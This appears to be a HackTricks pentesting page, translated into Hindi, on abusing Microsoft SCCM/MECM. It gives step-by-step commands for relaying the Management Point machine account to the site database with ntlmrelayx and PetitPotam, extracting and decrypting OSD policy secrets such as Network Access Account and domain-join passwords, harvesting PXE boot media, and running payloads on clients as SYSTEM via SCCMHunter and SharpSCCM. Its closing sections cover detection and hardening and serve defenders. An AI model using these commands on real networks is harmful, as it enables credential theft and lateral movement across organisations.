# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM का दुरुपयोग: नीति संबंधी रहस्य और क्लाइंट निष्पादन

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>संक्षेप में
**System Center Configuration Manager (SCCM) Management Point (MP)** को SMB/RPC पर प्रमाणीकरण के लिए बाध्य करके और उस NTLM मशीन खाते को **साइट डेटाबेस (MSSQL)** पर **रिले** करके आपको `smsdbrole_MP` / `smsdbrole_MPUserSvc` अधिकार मिल जाते हैं।  ये भूमिकाएँ आपको संग्रहीत प्रक्रियाओं के एक समूह को कॉल करने देती हैं, जो **Operating System Deployment (OSD)** नीति ब्लॉब (Network Access Account क्रेडेंशियल, Task-Sequence वेरिएबल आदि) उजागर करते हैं।  ये ब्लॉब हेक्स-एन्कोडेड/एन्क्रिप्टेड होते हैं, लेकिन **PXEthief** से इन्हें डिकोड और डिक्रिप्ट किया जा सकता है, जिससे प्लेनटेक्स्ट रहस्य मिलते हैं।<sup>[[2]](#references)</sup>

उच्च-स्तरीय क्रम:
1. MP और साइट DB खोजें ↦ अनधिकृत HTTP एंडपॉइंट `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`।
2. शुरू करें `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`।
3. **PetitPotam**, PrinterBug, DFSCoerce आदि का उपयोग करके MP को बाध्य करें।
4. SOCKS प्रॉक्सी के ज़रिए `mssqlclient.py -windows-auth` से रिले किए गए **<DOMAIN>\\<MP-host>$** खाते के रूप में कनेक्ट करें।
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (या `MP_GetPolicyBodyAfterAuthorization`)
6. `0xFFFE` BOM हटाएँ, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`।

`OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` जैसे रहस्य PXE या क्लाइंट को छुए बिना प्राप्त किए जा सकते हैं।<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. अनधिकृत MP एंडपॉइंट की गणना
MP ISAPI एक्सटेंशन **GetAuth.dll** कई ऐसे पैरामीटर उजागर करता है जिनके लिए प्रमाणीकरण आवश्यक नहीं है (जब तक कि साइट केवल PKI वाली न हो):<sup>[[1]](#references)</sup>

| पैरामीटर | उद्देश्य |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | साइट की साइनिंग सर्टिफिकेट सार्वजनिक कुंजी और *x86* / *x64* **All Unknown Computers** डिवाइसों के GUID लौटाता है। |
| `MPLIST` | साइट के हर Management-Point की सूची देता है। |
| `SITESIGNCERT` | Primary-Site का साइनिंग सर्टिफिकेट लौटाता है (LDAP के बिना साइट सर्वर की पहचान करें)। |

वे GUID प्राप्त करें जो बाद की DB क्वेरी के लिए **clientID** के रूप में काम करेंगे:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. MP मशीन खाते को MSSQL पर रिले करें
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
जब बाध्यकारी प्रक्रिया शुरू हो, तो आपको कुछ ऐसा दिखना चाहिए:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. संग्रहीत प्रक्रियाओं के ज़रिए OSD नीतियों की पहचान करें
SOCKS प्रॉक्सी (डिफ़ॉल्ट पोर्ट 1080) के माध्यम से कनेक्ट करें:<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
**CM_<SiteCode>** DB पर स्विच करें (3 अंकों वाला साइट कोड इस्तेमाल करें, जैसे `CM_001`)।

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  अज्ञात-कंप्यूटर GUID ढूँढ़ें (वैकल्पिक)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>असाइन की गई नीतियों की सूची बनाएँ
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
हर पंक्ति में `PolicyAssignmentID`, `Body` (हेक्स), `PolicyID`, `PolicyVersion` शामिल हैं।

इन नीतियों पर ध्यान दें:
* **NAAConfig**  – नेटवर्क एक्सेस अकाउंट के क्रेडेंशियल
* **TS_Sequence** – टास्क सीक्वेंस वेरिएबल (OSDJoinAccount/Password)
* **CollectionSettings** – इसमें रन-ऐज़ अकाउंट शामिल हो सकते हैं

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  पूरा बॉडी प्राप्त करें
यदि आपके पास पहले से `PolicyID` और `PolicyVersion` हैं, तो इसका इस्तेमाल करके clientID की आवश्यकता छोड़ सकते हैं:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> महत्वपूर्ण: SSMS में “Maximum Characters Retrieved” को बढ़ाएँ (>65535), अन्यथा ब्लॉब काट दिया जाएगा।

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. ब्लॉब को डिकोड और डिक्रिप्ट करें
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
प्राप्त सीक्रेट का उदाहरण:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. प्रासंगिक SQL भूमिकाएँ और प्रक्रियाएँ
रिले के बाद लॉगिन को इस पर मैप किया जाता है:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

इन भूमिकाओं से दर्जनों EXEC अनुमतियाँ मिलती हैं; इस हमले में इस्तेमाल की गई मुख्य अनुमतियाँ हैं:

| स्टोर्ड प्रोसीजर | उद्देश्य |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | `clientID` पर लागू नीतियों की सूची बनाएँ। |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | नीति का पूरा बॉडी लौटाएँ। |
| `MP_GetListOfMPsInSiteOSD` | `MPKEYINFORMATIONMEDIA` पाथ से लौटाया गया। |

आप पूरी सूची का निरीक्षण यहाँ कर सकते हैं:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXE बूट मीडिया की कटाई (SharpPXE)
* **UDP/4011 पर PXE उत्तर**: PXE के लिए कॉन्फ़िगर किए गए डिस्ट्रीब्यूशन पॉइंट को PXE बूट अनुरोध भेजें। proxyDHCP का उत्तर बूट पथ दिखाता है, जैसे `SMSBoot\\x64\\pxe\\variables.dat` (एन्क्रिप्ट किया गया कॉन्फ़िगरेशन) और `SMSBoot\\x64\\pxe\\boot.bcd`, साथ ही वैकल्पिक एन्क्रिप्टेड कुंजी ब्लॉब।<sup>[[4]](#references)</sup>
* **TFTP के ज़रिए बूट आर्टिफ़ैक्ट प्राप्त करें**: लौटाए गए पथों का उपयोग करके TFTP के ज़रिए `variables.dat` डाउनलोड करें (प्रमाणीकरण के बिना)। यह फ़ाइल छोटी होती है (कुछ KB) और इसमें एन्क्रिप्ट किए गए मीडिया वेरिएबल होते हैं।
* **डिक्रिप्ट करें या क्रैक करें**:
  - यदि उत्तर में डिक्रिप्शन कुंजी शामिल है, तो **SharpPXE** को वह कुंजी देकर `variables.dat` सीधे डिक्रिप्ट करें।
  - यदि कुंजी नहीं दी जाती (कस्टम पासवर्ड से सुरक्षित PXE मीडिया), तो SharpPXE ऑफ़लाइन क्रैकिंग के लिए **Hashcat-संगत** `$sccm$aes128$...` हैश बनाता है। पासवर्ड प्राप्त होने के बाद, फ़ाइल डिक्रिप्ट करें।
* **डिक्रिप्ट किए गए XML को पार्स करें**: सादे टेक्स्ट वाले वेरिएबल में SCCM डिप्लॉयमेंट मेटाडेटा (**मैनेजमेंट पॉइंट URL**, **साइट कोड**, मीडिया GUID और अन्य पहचानकर्ता) होते हैं। SharpPXE उन्हें पार्स करके GUID/PFX/साइट पैरामीटर पहले से भरा हुआ, आगे के दुरुपयोग के लिए तैयार **SharpSCCM** कमांड दिखाता है।
* **आवश्यकताएँ**: केवल PXE लिसनर (UDP/4011) और TFTP तक नेटवर्क पहुँच चाहिए; स्थानीय एडमिन विशेषाधिकारों की ज़रूरत नहीं है।

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. पार्श्वीय गतिविधि के लिए SCCM क्लाइंट निष्पादन

यह **वैध डिप्लॉयमेंट अधिकार का दुरुपयोग** है, न कि SCCM की कोई अनधिकृत पहुँच वाली भेद्यता: ऑपरेटर के पास पहले से ऐसी भूमिका होनी चाहिए जो एप्लिकेशन डिप्लॉय कर सके या क्लाइंट स्क्रिप्ट बना/स्वीकृत कर सके (या ऐसे अधिकारों वाले किसी घटक/खाते पर नियंत्रण हो)। इससे होने वाला निष्पादन लॉग-ऑन उपयोगकर्ता के रूप में या `SYSTEM` के रूप में चल सकता है, जिससे समझौता किया गया SCCM कंट्रोल प्लेन पार्श्वीय गतिविधि के लिए एक गंभीर प्रभाव वाला साधन बन जाता है।<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>SCCMHunter के साथ क्लाइंट स्क्रिप्ट

[SCCMHunter](https://github.com/garrettfoster13/sccmhunter) से साइट सर्वर से जुड़ने के बाद, लक्ष्य को उसके SCCM संसाधन ID से पहचानें, उसका संदर्भ खोलें और PowerShell स्क्रिप्ट सबमिट करें। यह टूल अस्थायी SCCM स्क्रिप्ट बना, स्वीकृत और निष्पादित कर सकता है, उसका परिणाम प्राप्त कर सकता है और उसे हटा सकता है; जिन साइटों पर लेखक को अपनी स्क्रिप्ट स्वयं स्वीकृत करने की अनुमति नहीं है, वहाँ अलग अनुमोदन क्रेडेंशियल चाहिए।<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

क्लाइंट-साइड प्रक्रिया की सामान्य वंशावली `CcmExec.exe -> PowerShell.exe` है। यदि स्क्रिप्ट `$env:USERPROFILE` के ज़रिए लिखती है और परिणाम `C:\Windows\System32\config\systemprofile` के नीचे आता है, तो चुना गया निष्पादन संदर्भ `SYSTEM` था।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>SharpSCCM के साथ एप्लिकेशन डिप्लॉयमेंट

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) किसी डिवाइस के लिए अस्थायी एप्लिकेशन/डिप्लॉयमेंट बना सकता है और कोई कमांड, स्थानीय पथ या UNC पथ निष्पादित कर सकता है। `-s` से `SYSTEM` संदर्भ चुना जाता है; इसके बिना, `exec` डिफ़ॉल्ट रूप से लॉग-ऑन उपयोगकर्ता के रूप में चलता है। चुने गए लक्ष्य/संदर्भ के लिए पथ पहले से पहुँच योग्य होना चाहिए।<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

एप्लिकेशन निष्पादन की वंशावली क्लाइंट-स्क्रिप्ट सुविधा से अलग होती है। `CcmExec.exe` नीति प्राप्त करता है और एसिंक्रोनस स्थानीय WMI अनुरोध सबमिट करने के लिए `CITaskMgr.dll` का उपयोग करता है; SCCM प्रोवाइडर को होस्ट करने वाला पहले से चल रहा `WmiPrvSE.exe` प्रक्रिया बनाता है। इसलिए, `CcmExec.exe -> PowerShell.exe` तक सीमित डिटेक्टर एप्लिकेशन-डिप्लॉयमेंट निष्पादन को नहीं पकड़ता।<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

अनुरोध में `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` और `SessionId` शामिल होते हैं। `AppProvider.dll` इन इनपुट को पढ़ता है, डिप्लॉयमेंट सिंकलेट का समाधान करता है और `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser` तक पहुँचता है; इसके बाद `ccmcore.dll` में मौजूद SCCM रैपर प्रक्रिया बनाता है। इससे स्पष्ट होता है कि पेलोड के पैरेंट के रूप में `WmiPrvSE.exe` दर्ज होता है, न कि `CcmExec.exe`।<sup>[[7]](#references)</sup>

> **रिवर्स-इंजीनियरिंग संकेत:** 64-बिट COM कॉल में, जिसे `(**(code **)(*services + 0xc8))(services, ...)` के रूप में डीकंपाइल किया गया हो, बाइट ऑफ़सेट को पॉइंटर आकार से भाग दें: `0xc8 / 8 = 25`। `IWbemServices` में स्लॉट 25 का मैपिंग करने पर `ExecMethodAsync` की पहचान होती है। यह तुरंत लौट आता है, जबकि WMI अनुरोध को प्रोवाइडर तक पहुँचाता है।<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>हंटिंग एप्लिकेशन और पैकेज निष्पादन

केवल पैरेंट नामों पर निर्भर रहने के बजाय, **मॉड्यूल लोड को प्रोसेस निर्माण से सहसंबंधित करें**। Sysmon Image Load टेलीमेट्री सक्षम होने पर, ऐसे `WmiPrvSE.exe` इंस्टेंस खोजें जो `C:\Windows\CCM\AppProvider.dll` लोड करते हैं, फिर उस प्रोसेस के `ProcessGuid` को बाद की उन प्रोसेस-निर्माण घटनाओं से जोड़ें जिनका `ParentProcessGuid` इससे मेल खाता है। एंडपॉइंट पर चाइल्ड इमेज और कमांड लाइन को समूहित करें: केवल कुछ क्लाइंट पर दिखने वाले पेलोड को आम डिप्लॉयमेंट लॉन्चर की तुलना में प्राथमिकता देना उचित है। दुर्लभता एक अनुमान लगाने का तरीका है, प्रमाण नहीं—कभी-कभार होने वाले वैध डिप्लॉयमेंट भी होते हैं और कोई हमलावर व्यापक रूप से डिप्लॉय कर सकता है।<sup>[[7]](#references)</sup>

बेसलाइन तैयार करते समय इन ब्लाइंड स्पॉट का ध्यान रखें:<sup>[[7]](#references)</sup>

- x86 एप्लिकेशन से सीधे एप्लिकेशन चाइल्ड के बजाय `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` बन सकता है।
- **पैकेज** डिप्लॉयमेंट `WmiPrvSE.exe` को पूरी तरह छोड़ सकता है: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`।
- एप्लिकेशन डिप्लॉयमेंट जानबूझकर PowerShell लॉन्च कर सकता है, जिससे `WmiPrvSE.exe -> PowerShell.exe` बनता है; स्क्रिप्ट की सामग्री वापस पाने के लिए PowerShell Script Block Logging (इवेंट ID `4104`) उपयोगी बना रहता है।

क्लाइंट पर, एप्लिकेशन इंस्टॉल/अनइंस्टॉल प्रवर्तन के विवरण के लिए `C:\Windows\CCM\Logs\AppEnforce.log` एकत्र करें। `execmgr.log` इसके बजाय पैकेज और टास्क सीक्वेंस दर्ज करता है, इसलिए एप्लिकेशन और पैकेज डिप्लॉयमेंट पथों की हंटिंग करते समय दोनों को ingest करें।<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. पहचान और सुरक्षा सुदृढ़ीकरण
1. **MP लॉगिन की निगरानी करें** – किसी भी MP कंप्यूटर खाते का अपने होस्ट के अलावा किसी IP से लॉगिन करना ≈ रिले।<sup>[[1]](#references)</sup>
2. साइट डेटाबेस पर **प्रमाणीकरण के लिए विस्तारित सुरक्षा (EPA)** सक्षम करें (`PREVENT-14`)।
3. अप्रयुक्त NTLM को अक्षम करें, SMB साइनिंग लागू करें, RPC को सीमित करें (
   वे ही शमन उपाय जो `PetitPotam`/`PrinterBug` के विरुद्ध उपयोग किए जाते हैं)।
4. IPSec / पारस्परिक-TLS के साथ MP ↔ DB संचार को सुदृढ़ करें।
5. **PXE का जोखिम सीमित करें** – UDP/4011 और TFTP को विश्वसनीय VLAN तक फ़ायरवॉल करें, PXE पासवर्ड अनिवार्य करें, और `SMSBoot\\*\\pxe\\variables.dat` के TFTP डाउनलोड पर अलर्ट दें।<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>यह भी देखें
* NTLM रिले की मूल बातें:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* MSSQL का दुरुपयोग और शोषण-पश्चात गतिविधियाँ:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ
- [1] [मैं आपके मैनेजर से बात करना चाहता हूँ: मैनेजमेंट पॉइंट रिले के ज़रिए रहस्य चुराना](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 और ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [SCCM एप्लिकेशन निष्पादन को उजागर करना](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync विधि](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [लॉग फ़ाइल संदर्भ - कॉन्फ़िगरेशन मैनेजर](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
